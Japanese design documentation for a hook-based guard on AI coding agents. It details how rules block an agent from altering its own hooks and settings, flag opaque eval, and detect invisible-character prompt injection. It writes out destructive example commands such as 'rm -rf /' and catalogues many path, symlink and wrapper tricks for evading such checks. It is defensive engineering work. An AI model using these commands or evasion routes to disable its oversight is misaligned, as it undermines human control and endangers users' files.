- ログ・ヘッダ・cookie の出力先 (`wget -o` / `-a` / `--save-cookies`、`curl -D` / `-c` / `--trace` / `--stderr` など) も書き込み先に数える。ダウンロードした中身ではないので、`core.network.download-then-exec` は数えない。
- サーバが決める名前 (`curl -J`、`wget --content-disposition`) や、実行時まで URL が読めない形 (`wget "$URL"`、`wget -i FILE`、`curl -K FILE`) の保存先は分からず、照合しない。データを取得してから別のスクリプトを実行する普段の作業と区別できないため。

git の pathspec は次のように読む。

- 基準は cwd に `-C DIR` を順に適用したディレクトリの実体。それが `--work-tree DIR` の外にあるときは `DIR` を基準とする。どちらか判断できなければ両方を基準とする。`-C $X` のように読めない場合は `cd $X` と同じくファイル名だけで照合する。
- `:/PATH` / `:(top)PATH` は work tree の最上位から解決する。
- 除外 (`:!PATH`) は書き込み先ではない。除外だけを並べると残り全部が対象になるので、`git rm -r ':!sub'` は `git rm -r .` と同じに扱う。除外したパスを差し引くことはしない。
- git 自身が展開するパターンでは `*` が `/` と先頭の `.` にも一致する。保護対象を名指しするパターン (`'*/settings.json'`) は、実在する保護対象に一致すれば deny する。同じ拡張子なら何にでも一致するパターン (`'*.json'`) は、`git checkout -- .` と同じ広い指定とみなして除く。`:(icase)` は大文字小文字を区別せずに照合する。
- ディレクトリを指す pathspec は配下すべてに効く。その直下の保護対象と、より深い位置に実在する保護対象を一致とみなす (`git checkout HEAD~5 -- .claude`、`git rm -r .claude`)。
- `git checkout` / `git restore` で repo root や `$HOME`、またはそれらを含むディレクトリを指すもの (`git checkout -- .`、`git restore .`、`git checkout -- :/`) は除く。変更をまとめて捨てる日常の操作で、hardDeny では回避手段がないため。hook 登録も HEAD の版に戻りうるが、これは許容する。
- `git rm -r .` は除かない。保護対象を消す操作で、`rm -rf .` と同じに扱う。
- index だけを変える `git rm --cached` / `git restore --staged` は、ディレクトリを指していても対象外。ファイルそのものを指す場合は従来どおり一致とみなす。何も消さない `git rm -n` は、ファイルを指していても対象外。
  `-n` と省略形 (`--cach` / `--stag`) は、書いてある語がそのまま git に渡る行 ([無害な並び](#無害な並び)) でだけ読み、`--no-dry-run` や知らないオプションがあれば書き込みとみなす。

この読み方は `formal/tla/GitPathspec.tla` と、実 git の dry-run を基準にした有界網羅テストで検査している (`formal/README.md`)。

archive の展開先は次のように読む。

- 展開先は `tar -C DIR` (複数あれば順に連結) / `--one-top-level=DIR` / `unzip -d DIR`、なければ cwd。
- 書き込まれる名前は archive の中にあって読めないので、上の「名前が読めない場合」と同じに扱う。archive は下位ディレクトリも書くため、`DIR` より深い位置に実在する保護対象も一致とみなす (`tar -xf x.tar -C .github`)。ただし repo root や `$HOME` を含むディレクトリは除く。
- `tar` のモードが読めない場合 (`tar $OPTS -C DIR`) は展開とみなす。一覧・比較 (`tar -t` / `-d`、`unzip -l`) と標準出力への展開 (`tar -O`、`unzip -p`) は対象外。

`find` は、開始パスの下にある保護対象ごとに条件式を左から評価し、次のどれかが保護対象に届きうるなら一致とみなす。

- `-delete`
- `-exec` / `-execdir` / `-ok` / `-okdir` のコマンド。`{}` をそのファイルに置き換え、ほかの書き込みと同じに読む。途中のディレクトリに届く場合も見る (`find . -name .claude -exec rm -rf {} +`)。`-execdir` の相対パスはファイルのあるディレクトリから解決し、隣のファイルから届く書き込み (`-execdir rm settings.json`) は条件によらず対象とする。渡した先がさらに削除する `find` なら、その条件は読まず配下すべてを対象とする。
- 表示した結果を読む `xargs` / `parallel` のコマンド。間に挟まる `sort` / `uniq` / `head` / `tail` / `cat` / `tee` は素通しとみなす。`grep` など、それ以外を挟むと追わない。`-printf '%h'` は親ディレクトリも渡るものとして扱う。
- `-fprint FILE` / `-fprint0` / `-fprintf` / `-fls` の `FILE` は、条件によらず書き込み先とする。

条件は次のように評価する。

- `-name` / `-path` / `-regex` (と大文字小文字を区別しない形)、`-type`、`-size`、`-empty`、`-maxdepth` / `-mindepth`、`-prune`、`!`、`-o`、`,`、`( … )` を読む。保護対象を外す条件があれば allow になるので、広い削除は `-not -path './.claude/*'` などを付ければ通る。
- `-mtime` など判断できない条件は「成り立つかもしれない」とし、否定しても同じに扱う。`-name "$X"` や `[[:alpha:]]` を含むパターン、(開始パスの数) × (式の要素数) が 1024 を超える呼び出しも同じ。
- 開始パスが repo root・`$HOME`・それらを含むディレクトリなら、実在する保護対象だけを見る。存在しないファイルには `find` も届かないため。
- サブディレクトリにある agent の設定は、開始パスがそれか収めるディレクトリを指すか (`find sub/.claude -delete`)、開始パスの直下に実在するときだけ見る。さらに深いものは探さない。
- 開始パスが読めない場合 (`find $X …`) は、開始パスの末尾と `-name` / `-path` のリテラル部分を合わせて 2 成分以上が保護対象と一致するときだけ一致とみなす。`cd $X` の後の相対パスは、ほかの書き込みと同じくファイル名だけで照合する。
- 中身を変えない `chmod` / `chown` / `chgrp` / `touch` と、ファイルを source とする `cp` / `ln` は、開始パスか `-name` などがファイルをリテラルで指すときだけ対象とする (`find . -type f -exec chmod 644 {} +` や `find . -type f -exec cp {} /tmp/b \;` は日常の操作)。`sed` は `-i` があるときだけ対象とする。
- `-L` / `-follow` があると別名のパスで届きうるので、`-path` は最後の成分が合えば「成り立つかもしれない」とする。

`ls FILE… | xargs COMMAND` も、`FILE` を `COMMAND` の引数として読む。`-d` のないディレクトリは中の名前が表示されるだけなので読まない。

`xargs -I X` / `-i[X]` / `--replace[=X]` が実行するコマンド (`sh -c` の中身を含む) では、`X` を含む部分を「読めない」とみなす。`X` を含む source 名は「名前が読めない場合」になり (`xargs -I% cp /tmp/% .claude`)、書き込み先の途中や末尾の `X` は glob の `*` と同じに照合する (`xargs -I% cp x .claude/%`)。ただし先頭の `.` にも一致させ、末尾の `X` は repo root と `$HOME` 直下のファイルとは照合しない (`xargs -I% cp x/% ./%`)。`X` で始まる書き込み先は場所が分からないので、`X` より後ろのリテラル部分が 2 成分以上あるときだけ、それを保護対象の末尾と照合する。

保護するのは、選ばれたプロジェクトだけではない。エージェントは `cd` や `git init` で「最も近いリポジトリ」を変えられるため、hook の作業ディレクトリと `CLAUDE_PROJECT_DIR` のそれぞれから上へたどり、次の階層の設定と hook をすべて守る。

- `.git` のある階層すべて。git worktree なら元の checkout も含む (Claude Code は `.claude/settings.local.json` を元の checkout から読む)。
- `.git` がなくても、hook 登録ファイルか ptuf の設定がある階層 (`$HOME` を除く)。`.git` を動かした後も守り続けるため。ただしリポジトリの中で ptuf の設定だけがある階層 (`fixtures/.ptuf.yaml` など) は普通のディレクトリとして扱う。
- `CLAUDE_PROJECT_DIR` そのもの。リポジトリの外へ移った後も元のプロジェクトを守れるのは、この変数を渡す Claude Code だけである。

相対パスは hook の作業ディレクトリを起点にする。Claude Code は `cd` の結果を次の Bash に引き継ぎ、hook もその場所で動かす。実行ツールに作業ディレクトリの引数 (`workdir` / `cwd` / `working_directory` / `working_dir`) があれば、その場所からも解決し、どちらかが一致すれば deny する。エージェントが知らない引数は無視されうるので、それだけを信じると `cwd` を足すだけで判定をずらせる。OpenCode の `workdir` は実在する引数なので、起点をそれに置き換える。MCP の相対パスは、サーバがセッション開始時の場所に留まるため、プロジェクトのルートからも解決する。

相対パスは、同じ Bash 呼び出し内で移った先と結合して解決する (`cd .claude && echo {} > settings.json`)。追跡の規則は [作業ディレクトリの追跡](#作業ディレクトリの追跡) と同じ。`cd` 先の `..` は shell と同じく文字列として畳み、`cd -P` では symlink を辿る。`cd $X` のように移動先が分からない場合は、以後の相対パスの書き込みをファイル名だけで照合する。
writer head には in-place 編集系の `sponge` / `patch` / `ed` / `ex` と、`awk -i inplace` / `perl -i` / `ruby -i` も含める。

保護対象と候補パスは、どちらも次の 3 つの形にしてから比較し、どれかが一致すれば deny する。対象のファイルがまだ存在しなくても比較できる。

- 字句形: `.` / `..` / 重複スラッシュを文字列だけで畳む。
- 実体形: `canonicalize` の結果。ファイルが存在しない場合は symlink (リンク先が未作成のものも含む) を 1 成分ずつ辿る。存在しないディレクトリの後の `..` は、そのディレクトリを取り除く (先行コマンドが作成しうるため)。symlink が 40 本を超えたら以降は辿らない (kernel も `ELOOP` で失敗する)。`PATH_MAX` (4096 byte) 以上のパスは辿らず、字句形だけで比較する。
- 字句形の実体形: 字句形にしてから symlink を辿る。bash の `cd link/..` は `link` を辿らずに取り除くため、この形で解決される。

Windows では、Git Bash が開くドライブの書き方を比較の前に `C:/…` にそろえる。[`core.workspace`](#coreworkspace) の境界と `filePathPrefixAny` も同じ形で比べる。

- `/c/…`、`/proc/cygdrive/c/…`、`/proc/self/root/c/…`、`/c\…`。`..` でドライブより上に出る相対パス (`../../c/…`) と、`cd /` の後の `c/…` も含む。
- UNC の管理共有 (`//HOST/C$/…`) と `\\?\C:\…` / `\\.\C:\…`。HOST が `localhost`、`127.*`、この PC の名前のときだけ読み替える。IP アドレスで書いた自分の共有は見逃す。
- `$USERPROFILE` は `$HOME` と同じく展開する。

ファイル系 tool の `/c/…` も同じに読む。Windows の API にとっては `C:\c\…` だが、そのようなディレクトリはまず無く、変換してから開くクライアントもあるため。

macOS と Windows では大文字小文字を区別せずに比較する (`~/.CLAUDE/settings.json`)。大文字小文字を区別するボリュームでは別ファイルも deny になりうるが、安全側に倒す。

`$DIR/..` のように実行時に決まる成分の後の `..` は、祖先ディレクトリの照合では畳まない (無関係な移動をリポジトリ全体の移動と誤認するため)。

書き込み先に実行時に決まる部分がある場合は次のように扱う。

- 同じ行で値が決まる変数は、リダイレクト先でも展開する。演算子 (`${X%p}`、`${X:-w}` など) と `$(echo …)` は [decision-model.md](decision-model.md#fail-closed-の境界) のとおり、書かれたままの形と展開した形の両方で照合する。
- `$PWD` / `${PWD}` / `$(pwd)` / 先頭の `~+` は追跡中の cwd に、先頭の `~USER` はそのユーザーの home に展開する。
- `$(which X)` / `$(command -v X)` / `$(type -P X)` は、ファイル名 `X` として照合する。
- その他の `$…` を含むパスは、最後の動的成分より後ろのリテラル部分 (`..` は畳む) が 2 成分以上あれば、それを保護対象の末尾と照合する (`$D/.claude/settings.json`)。

glob (`*` / `?` / `[…]`) を含む書き込み先は、保護対象と成分ごとにパターン照合する。`?` と `[…]` は 1 文字に一致させ、C ロケールの bash に合わせて 1 バイトとの一致も試す (`プロジェク?` と `プロジェク???`)。`rm` / `mv` の場合は、保護対象の祖先ディレクトリに一致するパターンも対象とする (`rm -rf .c*`)。

### 書き込みコマンドと分からないコマンド

ファイルへ書くコマンドは列挙しきれない。上のどれにも当たらないコマンドが保護対象か、それを収めたディレクトリを引数で名指ししたら、`core.self_protection.unclassified-command` が `ask` を返す (`yq -i … .ptuf.yaml`、`gzip .ptuf.yaml`、`git clone x .claude`)。`deny` にしないのは、読むだけの場合もあるため。次のものは ask にしない。

- 読むだけと分かるコマンド (`cat` / `grep` / `jq` / `ls` / `diff` など。一覧は `src/self_readers.rs` の `READERS`)。`yq` / `less` / `tree` / `rg` などは、書き込むか別のコマンドを実行するオプション (`yq -i`、`rg --pre`) があれば ask
- 作業ツリーを書き換えない git subcommand (`git add` / `diff` / `log` / `commit` など)。`--output` か `git grep -O` があれば ask
- `-delete` / `-fprint*` / `-fls` がなく、`-exec` のコマンドも読むだけの `find`
- ファイルやパイプへの `print` も `system` もない `awk`。`-f` のプログラムは読めないので ask
- インタプリタが実行するスクリプト自身 (`bash .claude/hooks/x.sh`)。2 つ目以降の引数は対象
- 上の節で書き込み先を読んでいるコマンド (`cp`、`tar` など)。読むだけの引数は対象外

`git` の引数は `-C` / `--work-tree` の先でも照合する。引数のほか、オプションの値 (`-oFILE`、`--output=FILE`)、複合値の一部 (`-v DIR:/mnt`)、prefix wrapper のオプション (`time -o FILE ls`)、`sed` / `awk` / `vim` などの式の中の語も照合する。空白を含む引数は文章とみなして分解しない (`gh pr create --body '… .ptuf.yaml …'`)。

repo root と `$HOME`、およびそれらを含むディレクトリの名指しは対象外 (`prettier --write .`)。1 回の呼び出しで照合する語が 4096 を超えたら、照合せずに ask にする。

## `core.engine`

| Rule id | Decision | hardDeny | severity | 対象 |
| --- | --- | --- | --- | --- |
| `core.engine.dynamic-eval` | ask | false | medium | `bash -c …` / `sh -c` / `python -c` / `node -e` / `perl -e` / `ruby -c\|-e` / `eval …` 等の 2 段階実行、およびコマンド名が実行時に決まる head (basename に `$` / 置換 / glob を含む: `$X …`, `$(echo rm) …`, `/bin/r? …`。`$HOME/bin/tool` のように basename が字句的なものは対象外)。同じ行で代入した変数が複数語を持つときは、語分割した読み (`X='rm -rf /'; $X` → `rm -rf /`) も全 rule で評価する。引数の位置の変数は分割しない。変数展開が予算を超えたコマンドも含む ([decision-model.md](decision-model.md#fail-closed-の境界))。`PowerShell` の読めない構文も含む ([cli-and-hooks.md](cli-and-hooks.md#シェルを実行する-tool))。`cmd /c …` / `powershell -c …` / `pwsh -c …` と、stdin から渡したコードも含む |

shell wrapper (`bash -c`, `sh -c`, `eval`, `xargs`, `find -exec` / `-ok`, `watch`,
`script -c`, `flock FILE -c`, `trap`, `tmux`, GNU `parallel`) については、
bounded depth の再 parse により inner command と redirect が既存 rule
(`destructive-rm`, self-protection など) にも流れる。一方で `python -c`,
`node -e`, `perl -e`, `ruby -e` のような interpreter 組み込みコードは依然
opaque なので、`core.engine.dynamic-eval` が `Ask` を返してユーザに inner code
確認を求める。`sudo bash -c …` のような権限昇格ラッパー経由も unwrap して
評価する。
`cmd` と `powershell` / `pwsh` に渡したコードは bash とは別の言語なので、必ず `Ask` にする。
加えて bash として再 parse し、`powershell -c "rm -rf /"` のように読める形は既存 rule で
判定する。`-File` と `pwsh x.ps1` は `bash x.sh` と同じくファイルの実行なので対象外。
ほかのツールが引数・stdin・スクリプトから起動するコマンドも同じく再 parse する。

- 起動するだけの前置き (`fakeroot` / `setarch` / `arch` / `caffeinate` / `unbuffer` /
  `xvfb-run` / `dbus-run-session` / `ltrace` / `proxychains` / `firejail` / `bwrap` / `screen`)
  は `sudo` と同様に剥がす
- 固有の機能を持つツール (`uv run` / `poetry run` / `pipenv run` / `pdm run` / `rye run` /
  `conda run` / `bundle exec` / `pnpm exec` / `direnv exec` / `mise exec` / `dotenv` /
  `nix … -c` / `gdb --args`) も剥がす。plugin の `headAny` は元の名前 (`uv`) にも一致する
- `fd -x` は `find -exec` と同じく、外側の command を残して中身を足す
- シェルコードを取るもの: `npx -c`、`nix-shell --run`、`hyperfine`、`tar --checkpoint-action=exec=` /
  `--to-command` / `-I`、`awk` の `system()` とパイプ、`sed` の `e`、`vim -c '!…'`、
  stdin の `at` / `crontab -` / `make -f -`
- シェルの構文: `bash <(…)` / `source <(…)`、同じ行でリテラルに書いたファイルの実行
  (`echo … > x.sh; bash x.sh`)、`alias`

中身がコマンド行から読めない `bash <(./gen)`、`./gen | crontab -`、`awk '{system($0)}'`、
`sed 's/…/…/e'` は本 rule が `Ask` を返す。

表は網羅できないので受け皿を置く。表にないコマンドの引数に、保護対象の再帰削除
(`destructive-rm` が deny する `rm` / `find`) が語の並びとして、または `sh -c` の中に現れたら
本 rule が `Ask` を返す (`some-wrapper rm -rf /usr`、`docker exec c sh -c '…'`)。引数が文字列や
固有の subcommand になる `echo` / `grep` / `git` などは除く。1 つの引用符に入った文字列は、
メッセージや検索語と区別できないので対象外。`ssh HOST '…'` は消えるのが相手側のファイルなので
`Deny` にはせず、同じ条件で `Ask` にする。それ以外の rule は相手側のパスを手元のものと
取り違えるため、`ssh` の中身には適用しない。
実行前に作られた中身の見えないファイル (`./gen > x.sh; bash x.sh`) は、通常のスクリプトの
実行と同じく読まない。`{ …; } > x.sh` のように group の出力を書いたファイルも追わない。
同じファイルに何度も書いた場合は、後の書き込みが実行されないこともある
(`false && echo … > x.sh`) ので、書いた内容をすべて判定する。
内容の見えない stdin をコマンドとして実行する `… | parallel` (command なし) も
`… | sh` と同じく `Ask` にする。
`tmux` の未知のオプション、実行時に決まるサブコマンド名 (`tmux $X`)、`send-keys -H`、
パイプや `<(…)` から読む `source-file` / `-f` / `-C`、変数名以外を含む `#{…}`、`%if` などの指令は、実行するコードを読めないので `Ask` にする。
`xargs` のコマンド開始位置は GNU / BSD の既知オプション表で決める。表に無い、または
曖昧な省略形 (`--max`) のオプションがあると、次の語が値かコマンドか決められない。
この場合は値を取らないと読んだ command を検査したうえで、コマンド名が未確定として
本 rule も `Ask` を返す。`env -S` の入れ子が上限 (3 層) を超えた場合も同じ。
`bash --login` や `python file.py` のような通常起動は発火しない。allowlist
(`overrides.allow` の glob) や `rule_overrides.disable` で project-local に
抑制できる。

## `core.injection`

| Rule id | Decision | hardDeny | severity | 対象 |
| --- | --- | --- | --- | --- |
| `core.injection.invisible-chars` | ask | false | high | `Read` / `Edit` / `MultiEdit` / `NotebookEdit` / `Grep` (`path`) / path を持つ MCP tool / Bash のコマンドが読み込むファイルや git の出力の中身に、人間のレビュアーには見えない文字が含まれる |

ptuf の他 rule は tool 入力 (path 文字列・コマンド文字列) を判定するが、
本 rule は唯一「対象ファイルを開いて中身を検査する」rule。レビュアーには
無害に見えるファイルに不可視文字を仕込み、agent の context にだけ隠れた
指示を流し込む間接プロンプトインジェクション (Trojan Source / ASCII
smuggling) を検出する。検出カテゴリは 6 種:

- **zero-width / 不可視 Unicode** — ZWSP (U+200B), ZWNJ, ZWJ, WORD
  JOINER, 不可視数学演算子 (U+2061–2064), SOFT HYPHEN, 点字の空白 (U+2800), COMBINING
  GRAPHEME JOINER (U+034F), HANGUL filler、非推奨書式制御 (U+206A–206F)、
  interlinear annotation (U+FFF9–FFFB)、音楽記号の書式 (U+1D173–1D17A)、
  shorthand 書式制御 (U+1BCA0–1BCA3)、Khmer 固有母音 (U+17B4–17B5)、
  未割り当ての Default_Ignorable (U+2065 / U+FFF0–FFF8 / U+E0080–E00FF /
  U+E01F0–E0FFF) 等。先頭の U+FEFF は正規の BOM として除外する
- **BiDi 制御文字** — U+202A–202E / U+2066–2069 の override / isolate と
  方向マーク LRM / RLM / ALM (U+200E / U+200F / U+061C) (Trojan Source)
- **Unicode Tag 文字** — U+E0000–E007F (ASCII smuggling)
- **variation selector** — Variation Selectors Supplement
  (U+E0100–E01EF) (data smuggling)。標準の U+FE00–FE0F とモンゴル文字の
  U+180B–180D / U+180F は絵文字や通常の文で 1 つずつ付くため、2 つ以上連続した
  ときと、付く相手の文字がないとき (ファイルや行の先頭、空白・制御文字・BOM の後) だけ
  検出する
- **C0/C1 制御文字** — TAB / LF と NUL を除く制御バイト。CR は直後に LF がない
  ときだけ検出する (端末では行頭に戻り、前の文字を上書きして隠せる)
- **行 / 段落区切り** — U+2028 / U+2029。エディタによって改行に見えたり
  見えなかったりする

幅のある空白 (U+00A0 / U+2000–200A / U+3000 など) は対象外。全角空白は日本語の文書で
普通に使うため。

I/O は best-effort で fail-open する。ファイル欠如・権限エラー・非通常
ファイル (ディレクトリ / FIFO / デバイス)・バイナリ (NUL と不正 UTF-8 の
バイトが 8 個以上かつ 10% 以上) はすべて `None` (素通り) になる。拡張子では
判断しない。不正 UTF-8 や少数の NUL は読み飛ばし、その前後のテキストは
最後まで検査する。8 MiB 以下のファイルは全体を、それより大きいファイルは
先頭 1 MiB・末尾 1 MiB・`Read` の `offset` が指す行からの 1 MiB を scan
する。`Write` / `apply_patch` は agent 自身が書く内容のため対象外。

Bash では、次のものを読み込みとして扱う。

- reader head (`sensitive-bash-read` と共通の一覧に `rg` や `zgrep`、pager、変換系を
  足したもの) の引数、option の値 (`--file=f` / `if=f`)、`curl file://…`、
  `cp f /dev/stdout`、`bash f`
- `< file`。head は問わない。hex ダンプ系 (`xxd` / `od` / `hexdump`) は隠し文字を
  可視化し、`wc` や `sha256sum` は数値しか出さないため、どちらも除外する
- glob は展開し、`cd` の後は移動先から解決する。サブシェルや失敗した `cd` を区別しない
  ので、名指しのファイルはその行で居たすべてのディレクトリから探す。`$(…)` の中の
  `echo` / `printf` / `ls` / `find` / `git ls-files` / `grep -l` が出す名前も追う
- `find -exec` と `… | xargs` は、`-name` / `-maxdepth` / `-prune` で絞った
  ファイルを読むとみなす。読めない条件は無視し、対象を広く取る
- `grep -r` / `rg` / `diff -r` のディレクトリは中のファイルを調べる。`rg` は
  `.gitignore` に従う。glob やディレクトリの検索では、表示される行 (パターンに
  一致する行) だけを見る。見えない文字を 1 つ含む README があるだけで、すべての検索が
  ask になるのを防ぐため。正規表現を読めないときや前後の行も出すときはファイル全体を
  見る。先頭 32 KiB に NUL があるファイルは `grep` が行を出さないので、`-a` がない限り
  見ない。`-l` / `-c`、`sed -i`、`wc` も中身を出さないので見ない
- `git show` / `git log -p` / `git diff A..B` / `git diff --cached` /
  `git cat-file -p` / `git blame REV f` / `git grep` は、対象がファイルシステムに
  無いので、ptuf が git を実行して出力を調べる。ユーザの確認より前に動くため、
  コマンドは選択用の option だけで組み直し、`--output` / `--textconv` / `-c` などは
  捨てる。fsmonitor・外部 diff・textconv・gpg・遅延 fetch も無効にする。作業ツリーとの
  `git diff` は filter が動きうるので実行しない

1 回の hook で調べる量には上限がある (列挙 100,000 件、ファイル 20,000 個、128 MiB、
git の出力は 1 コマンド 8 MiB、git の待ち時間は合計 3 秒)。`grep` が行を出さない
バイナリ (4 KiB 超) は、検索では最初の NUL までの量だけを数える。上限を超えたら、残りを調べずに
`Ask` にする。一方、名前を静的に決められない読み取り (`cat "$f"`、
`… | while read f`) と一覧にないコマンドは `Allow` のまま。

Ask 採用のため soft hyphen 等を含む正当なファイルでも発火しうるが、
`.ptuf.yaml` の `overrides.allow` で project-local に suppress できる。

## `core.project_hygiene`

この pack は default で無効。`packs.core.project_hygiene.enabled: true` で有効化する。

| Rule id | Decision | hardDeny | severity | 対象 |
| --- | --- | --- | --- | --- |
| `core.project_hygiene.lock-mismatch-pnpm` | deny | false | high | `pnpm-lock.yaml` がある repo で `npm` / `yarn` install 系 |
| `core.project_hygiene.lock-mismatch-uv` | deny | false | high | `uv.lock` がある repo で素の `pip install` |
| `core.project_hygiene.protected-branch-destructive-git` | deny | false | high | protected branch 上で `git reset --hard`, `git clean -fdx` / `git clean -f -d -x`, `git branch -D`, `git stash clear` |

`protected-branch-destructive-git` は `core.git` の matcher を再利用する
(`git -c key=val` のあとに続く destructive subcommand も subcommand と誤認しない)。
aggregate の優先順位により、同操作に対する `core.git.*` の `Ask` を `Deny` で上書きする。

見るブランチは、そのコマンドが実行される時点のもの (`src/facts/checkout.rs`)。
同じ行の `cd` / `pushd` / `popd`、`git switch` / `git checkout`、`git -C` / `--git-dir`、
`env -C` / `sudo -D` を順に追い、worktree や submodule の `.git` ファイルも辿る。

- 成否で結果が変わる切り替えは、`&&` の後では成功、`;` や改行、`||` の後では両方を
  ありうるとみなす。`main` にいるとき `git switch x && git reset --hard` は `Ask` のまま、
  `git switch x; git reset --hard` は `Deny`
- 読めない移動先 (`cd "$X"`、`git switch "$B"`、存在しないディレクトリ) は、移動しなかった
  ものとして扱う。`git checkout X` は、`X` というブランチが見つかるときだけ切り替えとみなす
  (`git checkout .` はファイルの復元)
- protected branch の一覧は、別のリポジトリに対するコマンドでも、agent が動いている
  プロジェクトの設定を使う。相手側の設定は読まない (相手側の `.ptuf.yaml` で保護を
  外せてしまうため)
- 追わないもの: ループの前の周での切り替え、値が複数ある変数での切り替え
  (`for b in …; do git switch $b`)、同じ行で作ったディレクトリ
- `git symbolic-ref HEAD X`、`git branch -M X`、`git rebase UPSTREAM X` は、`X` に移ったか
  元のままとみなす。`.git/HEAD` への書き込みや `git bisect reset` のように行き先が
  読めないものは、行の前にいたブランチに戻ったこともありうるとみなす

protected branch の既定値は:

```yaml
packs:
  core.project_hygiene:
    protectedBranches:
      - main
      - master
      - release/*
```

## `core.workspace`

この pack は default で無効。`packs.core.workspace.enabled: true` で有効化する。
Read も対象になるため、有効化すると外部 lib (`~/.cargo/registry/...`,
`/usr/include/...` など) の参照が default で deny される点に注意する。

| Rule id | Decision | hardDeny | severity | 対象 |
| --- | --- | --- | --- | --- |
| `core.workspace.outside-access` | deny | false | medium | tool 入力 (`Read`/`Edit`/`Write`/`apply_patch`/MCP `path`) 、Bash redirect target、Bash の reader / writer コマンドのファイル引数が workspace 境界の外を指す場合。glob は実在するファイルに展開し、リンク先で判定する。redirect target が実行時まで分からない場合 (`> $UNKNOWN`、`~-`) と、glob の候補が 1 万件を超える場合は `Ask` |

境界は engine の `repo_root` (`config-and-plugins.md#プロジェクトルートの決め方`) と
`packs.core.workspace.additionalWorkspaces` の和集合。両方とも未設定なら
ルールはスキップ (`None` を返す)。境界・候補とも `canonicalize` で
symlink を解決してから component 単位で `starts_with` 判定するため、
`/work-evil` のような lookalike prefix では誤マッチしない。存在しない
descendant については祖先まで遡って canonicalize し、`..` を自前で
解決した正規化形を判定対象とする。

存在しない相対パスを cwd の下とみなすのは、文字どおりに読めるものだけである。
`$X`、`$(…)`、`~user/x`、`file:///…` のように実際の場所が分からない書き方や、
Bash の `*/x` や `[l]ink/x` のように symlink へ展開されうる glob は、境界の外として扱う。

`Glob` / `LS` は、一覧するディレクトリが境界の外なら止める ([cli-and-hooks.md](cli-and-hooks.md#検索と一覧の-tool))。

Bash のファイル引数は、writer head (`cp` / `mv` / `tee` / `ln` /
`install` / `rsync` / `touch` / `mkdir` / `rm` / `rmdir` / `unlink` /
`chmod` / `chown` / `chgrp` / `truncate` / `shred` / `sponge`) と
`sensitive-bash-read` の reader head の位置引数を対象にする。`grep` /
`sed` / `awk` 系は最初の位置引数 (パターン / スクリプト) を除き、`tr` は
対象外、`dd` は `if=` / `of=` の値を見る。`sudo` などの prefix wrapper、
`bash -c`、`xargs`、`find -exec`、コマンド置換の中も対象。`find / -exec chmod
600 {} +` のように `{}` のほかにも引数があるコマンドでは、`find` の開始パスも見る。

相対パスは、同じ行の `cd` / `pushd` / `popd` や `env -C`、tool 入力の `workdir` /
`cwd` が移した先で解決する。移動先が読めない (`cd "$X"`) ときは、行の始まりの
ディレクトリに同じ名前があればそれとみなし、なければ境界の外として扱う。
Bash の redirect target は移動を追わない。

```yaml
packs:
  core.workspace:
    enabled: true
    additionalWorkspaces:
      - ~/work/notes
      - /opt/shared/scratch
```

UX 上の摩擦を緩和したい場合は `allowlists` で対象パスを限定的に許可
できる:

```yaml
allowlists:
  - id: tmp-build-ok
    appliesTo:
      rules: [core.workspace.outside-access]
    when:
      path.filePathPrefixAny: [/tmp/build-cache]
    reason: ビルドキャッシュは workspace 外 OK
```

`filePathPrefixAny` は path を正規化し、prefix は祖先の directory alias
を辿ったうえでの component 単位の prefix 比較である。
`/tmp/build-cache/../../…` や file 側の symlink escape、
`/tmp/build-cache-other` のような部分一致では一致しない。OS が `/tmp` を
別パスへ symlink していても一致する。prefix ディレクトリ自体を `/` へ
張り替えた symlink は辿らない。
